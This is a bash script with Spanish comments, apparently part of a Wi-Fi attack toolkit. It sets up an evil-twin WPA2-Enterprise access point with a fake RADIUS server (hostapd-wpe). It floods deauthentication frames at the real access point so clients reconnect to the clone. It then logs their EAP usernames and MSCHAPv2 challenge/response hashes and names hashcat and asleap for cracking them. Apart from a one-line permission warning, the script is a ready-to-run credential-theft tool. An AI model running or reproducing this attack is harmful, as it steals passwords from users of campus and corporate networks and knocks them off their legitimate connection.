#!/usr/bin/env bash
# =============================================================================
#  05-evil-twin-enterprise.sh — Evil twin WPA2-ENTERPRISE (hostapd-wpe)
# =============================================================================
#  Para redes Enterprise (802.1X): las que piden USUARIO + CONTRASEÑA al
#  conectarte (tipo campus / eduroam / empresa). A diferencia de WPA2-PSK, aquí
#  SÍ se puede mostrar CANDADO real y robar credenciales:
#
#    1. Levantamos un clon de la red con el MISMO nombre, WPA2-Enterprise
#       (candado) y un servidor RADIUS/EAP FALSO (hostapd-wpe).
#    2. Deauth al AP real -> los dispositivos se reconectan y, al intentar
#       autenticarse contra NUESTRO servidor, sueltan:
#         - el USUARIO (identidad EAP, en claro)
#         - el reto/respuesta MSCHAPv2  -> se crackea con hashcat/asleap
#    3. Guardamos todo. (No necesitamos que la auth tenga éxito: con el
#       challenge/response ya se crackea la contraseña del usuario.)
#
#  Esto NO sirve contra WPA2-PSK (una sola clave): para esas usa el evil twin
#  normal (04) o el handshake (03).
#
#  !!  Solo contra redes donde tengas permiso (tu U con autorizacion, lab).  !!
#  Uso:   sudo bash 05-evil-twin-enterprise.sh
# =============================================================================
DIR="$(cd "$(dirname "$0")" && pwd)"; source "$DIR/lib.sh"; need_root "$@"

# --- Localizar hostapd-wpe y su carpeta (con certs + eap_user) ---------------
WPE_BIN="$(command -v hostapd-wpe 2>/dev/null)"
WPE_DIR=""
if [ -n "$WPE_BIN" ]; then
  WPE_DIR="$(dirname "$WPE_BIN")"
elif [ -x "$DIR/hostapd-wpe-src/hostapd-2.6/hostapd/hostapd-wpe" ]; then
  WPE_DIR="$DIR/hostapd-wpe-src/hostapd-2.6/hostapd"; WPE_BIN="$WPE_DIR/hostapd-wpe"
fi
if [ -z "$WPE_BIN" ]; then
  err "No encuentro hostapd-wpe. Instálalo primero:"
  err "   sudo bash $DIR/instalar-hostapd-wpe.sh"
  exit 1
fi
# conf base que trae hostapd-wpe (con cert paths + eap_user ya resueltos)
BASECONF="$WPE_DIR/hostapd-wpe.conf"
[ -f "$BASECONF" ] || BASECONF="$(dirname "$WPE_DIR")/hostapd/hostapd-wpe.conf"
[ -f "$BASECONF" ] || { err "No encuentro hostapd-wpe.conf (¿faltó generar certs?). Corre el instalador."; exit 1; }
ok "hostapd-wpe: $WPE_BIN"

CREDS="$DIR/portal/credenciales-enterprise.log"
PIDS=()
limpiar(){ echo; warn "Limpiando…"
  for p in "${PIDS[@]}"; do kill "$p" 2>/dev/null; done
  pkill -f "hostapd-wpe" 2>/dev/null; pkill -f "aireplay-ng --deauth" 2>/dev/null
  ip addr flush dev "$IF_AP" 2>/dev/null
  nmcli dev set "$IF_AP" managed yes 2>/dev/null; nmcli dev connect "$IF_AP" 2>/dev/null
  monitor_off "$IF_ATACA"
  ok "Listo. Credenciales capturadas (si hubo) en: $CREDS"; exit 0; }
trap limpiar INT TERM HUP

# --- 1. Levantar el clon Enterprise (candado) con servidor EAP falso ---------
info "Clonando red ENTERPRISE '$SSID' (canal $CANAL) con servidor RADIUS falso…"
nmcli dev disconnect "$IF_AP" 2>/dev/null
nmcli dev set "$IF_AP" managed no 2>/dev/null
rfkill unblock wlan 2>/dev/null
sleep 1

# Conf temporal basada en la de hostapd-wpe, pero con NUESTRA interfaz/ssid/canal.
CONF="$WPE_DIR/evil-$$.conf"
grep -vE '^\s*(interface|ssid|channel|hw_mode)\s*=' "$BASECONF" > "$CONF"
{
  echo "interface=$IF_AP"
  echo "ssid=$SSID"
  echo "channel=$CANAL"
  echo "hw_mode=g"
} >> "$CONF"

HAPD_OK=0
for intento in 1 2 3; do
  ip link set "$IF_AP" down 2>/dev/null; sleep 1
  ip link set "$IF_AP" up   2>/dev/null; sleep 1
  ( cd "$WPE_DIR" && "$WPE_BIN" "$CONF" ) >"$DIR/portal/wpe-stdout.log" 2>&1 & HPID=$!
  sleep 4
  if grep -q "AP-ENABLED" "$DIR/portal/wpe-stdout.log" 2>/dev/null; then HAPD_OK=1; PIDS+=($HPID); break; fi
  warn "hostapd-wpe intento $intento falló, reintentando…"; kill "$HPID" 2>/dev/null; sleep 2
done
[ "$HAPD_OK" = 1 ] || { err "hostapd-wpe no inició:"; tail -6 "$DIR/portal/wpe-stdout.log"; rm -f "$CONF"; limpiar; }
ok "Clon Enterprise '$SSID' levantado (con candado WPA2-Enterprise)."

# --- 2. Deauth al AP real para forzar reconexiones -> credenciales ----------
info "Echando a los clientes del AP real (deauth broadcast) para que reconecten…"
monitor_on "$IF_ATACA" "$CANAL"
iw dev "$IF_ATACA" set txpower fixed 2000 2>/dev/null || true
for i in 1 2 3; do
  aireplay-ng --deauth 0 -a "$BSSID" "$IF_ATACA" >>"$DIR/portal/wpe-deauth.log" 2>&1 & PIDS+=($!)
done

# --- 3. Mostrar credenciales en vivo y guardarlas ----------------------------
: > "$CREDS"
ok "================= CAPTURA ENTERPRISE EN MARCHA ================="
ok " Cuando un dispositivo intente conectarse verás su usuario y hash aquí."
ok " Se guardan en: $CREDS   (crackea el hash con hashcat -m 5500 / asleap)"
ok " Ctrl+C para parar y limpiar."
echo "-----------------------------------------------------------------"
# hostapd-wpe imprime lineas 'username:', 'challenge:', 'response:', 'hashcat:'.
stdbuf -oL grep -iE "username|challenge|response|hashcat|jtr|NETNTLM|mschap" \
  <(tail -f "$DIR/portal/wpe-stdout.log") | tee -a "$CREDS"
